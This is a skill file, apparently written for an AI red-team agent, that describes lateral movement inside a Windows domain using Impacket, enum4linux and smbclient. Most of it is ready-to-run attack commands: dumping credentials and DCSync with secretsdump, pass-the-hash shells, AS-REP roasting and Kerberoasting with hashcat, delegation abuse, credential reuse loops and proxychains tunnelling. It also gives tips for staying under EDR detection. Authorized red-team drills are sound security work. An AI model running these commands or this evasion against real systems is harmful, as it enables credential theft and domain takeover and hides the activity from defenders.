---
name: lateral-movement
description: "Intranet lateral movement and privilege escalation: the Impacket suite (PtH/PsExec/WMI/DCOM/Kerberos/credential dumping) plus enum4linux/smbclient enumeration"
whenToUse: When already inside the intranet and you need to move laterally to other hosts with existing credentials or hashes, enumerate the domain environment, dump credentials, and find a path to the domain controller
role: internal
enabled: true
---

# Intranet Lateral Movement and Privilege Escalation (Impacket Suite)

Once you hold one machine and intranet reachability, **moving laterally to more hosts** (`server-host`) and **finding the domain controller / core systems** (`central-system`)
are the main line of the intranet phase. This machine ships **61 `impacket-*` commands** (bundled with Kali), which are the primary toolset for this phase.

## Local Tools

| Tool | Path | Purpose |
| --- | --- | --- |
| Impacket suite | `/usr/bin/impacket-*` (61 commands) | Protocol-level lateral movement, credential dumping, Kerberos attacks |
| enum4linux | `/usr/bin/enum4linux` | SMB/domain enumeration (users, shares, policy) |
| smbclient | `/usr/bin/smbclient` | Share browsing and read/write |
| nbtscan | `/usr/bin/nbtscan` | NetBIOS name scanning |
| proxychains4 | `/usr/bin/proxychains4` | Reach the intranet through a tunnel (**temporary `-f` configs only**) |

## 0. First Things First (Information Determines the Approach)

```bash
# 1) See what I have (credentials/hashes/domain info)
#    redteam_credential_list / redteam_access_list / redteam_asset_query
# 2) Enumerate the domain environment (once you have a domain account)
impacket-GetADUsers <domain>/<user>:<pass> -dc-ip <DC_IP> -all
impacket-GetADComputers <domain>/<user>:<pass> -dc-ip <DC_IP>
enum4linux -a <target>               # Enumerates users/shares/policy even without credentials

# 3) Shares and files
smbclient -L //<target> -N                                  # List shares over a null session
smbclient //<target>/<share> -U <user>%<pass>                # Read a share
impacket-smbclient <domain>/<user>:<pass>@<target>           # Interactive; supports cd/ls/get/put
```

**Intranet scanning still uses gogo/fscan** (skills `gogo-intranet` / `fscan-intranet`) — this skill covers "how to move once you are inside".

## 1. Credential Dumping (top priority after taking one machine)

```bash
# 1) Remote dump of SAM/LSA/SECRETS (requires admin credentials)
impacket-secretsdump <domain>/<user>:<pass>@<target>
impacket-secretsdump -hashes :<NThash> <domain>/<user>@<target>    # Dump directly with a hash

# 2) Dump the local SAM only
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# 3) DCSync (with domain admin / replication rights, grab every hash in the domain) — the key step straight to the domain controller
impacket-secretsdump <domain>/<admin>:<pass>@<DC_IP> -just-dc

# 4) Harvest plaintext/tickets: combine with target-side tools (e.g. mimikatz) or lsassy
#    Once you have hashes, crack offline with credential-attack or go straight to PtH (see below)
```

**Output handling**: register each dumped `NTLM` hash with `redteam_credential_add` (`source=credential dump`,
plaintext passwords go in `secret_value`, hashes in `note` or `secret_value` with the type annotated); keep files in `runs/`.

## 2. Pass-the-Hash (PtH: lateral movement without cracking)

```bash
# Command execution
impacket-psexec  -hashes :<NThash> <domain>/<user>@<target>          # Interactive SYSTEM shell (noisy)
impacket-wmiexec -hashes :<NThash> <domain>/<user>@<target>          # Semi-interactive, quieter (recommended)
impacket-atexec  -hashes :<NThash> <domain>/<user>@<target> "whoami" # Single command, quietest
impacket-smbexec -hashes :<NThash> <domain>/<user>@<target>          # Execution through a service

# Fetch files
impacket-smbclient -hashes :<NThash> <domain>/<user>@<target>

# Databases
impacket-mssqlclient -hashes :<NThash> <domain>/<user>@<target>
```

**psexec drops a service, is noisy, and may be blocked by AV**; prefer `wmiexec`/`atexec`.

## 3. Kerberos Attacks (when a domain environment exists)

```bash
# 1) Username enumeration + AS-REP harvesting (no password needed; finds accounts without pre-auth)
impacket-GetNPUsers <domain>/ -usersfile runs/users.txt -dc-ip <DC_IP> -format hashcat -outputfile runs/asrep.txt
hashcat -m 18200 runs/asrep.txt /usr/share/wordlists/rockyou.txt      # Offline cracking

# 2) Kerberoasting (find service accounts with SPNs, harvest TGS for offline cracking)
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile runs/kerberoast.txt
hashcat -m 13100 runs/kerberoast.txt /usr/share/wordlists/rockyou.txt

# 3) Ticket requests and use
impacket-getTGT <domain>/<user>:<pass> -dc-ip <DC_IP>            # Request a TGT → .ccache
export KRB5CCNAME=/path/to/user.ccache
impacket-wmiexec -k -no-pass <domain>/<user>@<target>            # Move laterally with the ticket

# 4) Delegation attacks (in-domain privilege escalation paths)
impacket-findDelegation <domain>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <spn> -impersonate administrator <domain>/<user>:<pass>
```

## 4. Credential Reuse (far faster than attacking; always try first)

After obtaining any account/hash, **try it laterally first** instead of rushing into new exploits:
1. Try the same password against other hosts (batch `wmiexec`) and other protocols (SMB/WinRM/RDP/SSH/MSSQL/MySQL);
2. Local admin password reuse (machines imaged from the same image often share the password) — **the highest-hit-rate trick in intranet lateral movement**;
3. Domain accounts → try every machine, share, and OA/mail/bastion/operations platform backend in the domain;
4. Hashes → PtH to every reachable host (write a loop, pair with `runs/hosts.txt`).

## 5. Working Through Tunnels (when internal targets are not directly reachable)

```bash
# Prefix every command with proxychains4 using a temporary config (never change the system config)
cat > runs/proxychains-1080.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f runs/proxychains-1080.conf impacket-wmiexec -hashes :<hash> <domain>/<user>@10.0.0.5
proxychains4 -f runs/proxychains-1080.conf enum4linux -a 10.0.0.6
# ⚠️ Note: proxychains only proxies TCP; Kerberos UDP and some reverse-connection scenarios need port mapping via chisel/frp
```

## 6. Discipline and Boundaries

1. **Converge first**: the goal of the intranet phase is **core systems** (domain controller / bastion / operations platform / database cluster / code repository / backup system),
   not attacking every machine once. Lateral movement is only the means; the scoring items are `server-host` and `central-system`.
2. **Noise control**: `psexec` leaves a service behind and `secretsdump` touches LSASS, so EDR will notice;
   prefer `wmiexec`/`atexec`, control the frequency, and never spray lateral movement across a whole subnet.
3. **Do not lock yourself out**: domain accounts hit lockout policy after consecutive failures; reuse existing credentials first, and follow the rate-limiting discipline in skill `credential-attack` for weak-password brute-forcing.
4. **No destructive operations**: do not stop services, change system configuration, or delete logs (except when the drill explicitly requires it and the user agrees).
5. **Register every new host**: `redteam_asset_add` (intranet asset, `scope` is automatically internal),
   `redteam_access_add` on successful access, and `redteam_credential_add` for credentials.

## 7. Output and Store Recording (Mandatory)

1. **Record a score for every host you moved to successfully**: `redteam_score_hit` (`server-host`), with `evidence` reading
   "source host → target host:port | which credential/hash | execution result" (e.g. `10.0.0.5 → 10.0.0.9:445|PtH local admin hash|whoami=nt authority\system`).
2. **Core system scores**: reaching a domain controller / bastion / operations platform / database cluster → `central-system`;
   obtaining a large volume of data → `bigdata-system` (**you must record actual counts; only >= 1,000,000 records counts**).
3. **Record credentials**: `redteam_credential_add`, state `source` explicitly (`credential dump`/`Kerberoasting`/`AS-REP`/`credential reuse`/`offline cracking`),
   the exact command in `tool`, plaintext passwords in `secret_value`, and file paths in `secret_ref`.
4. **Record access sessions**: `redteam_access_add` (`method=smb`/`wmi`/`pth`/`kerberos`/`ssh`/`rdp`).
5. For every key action, `redteam_chain_add`: `stage_code=internal` (intranet access) or `target` (target captured),
   **the exact command in `tool`** (including key arguments such as `-hashes`, `-k -no-pass` and the `proxychains4 -f ...` prefix),
   and a response summary in `result` — the report must be reproducible straight from it.
6. **Contribute back to the knowledge base**: verified, reusable exploit scripts go to `redteam_poc_add` (`category` + `engagement` + `asset_target` + `verified_note`, sanitized).
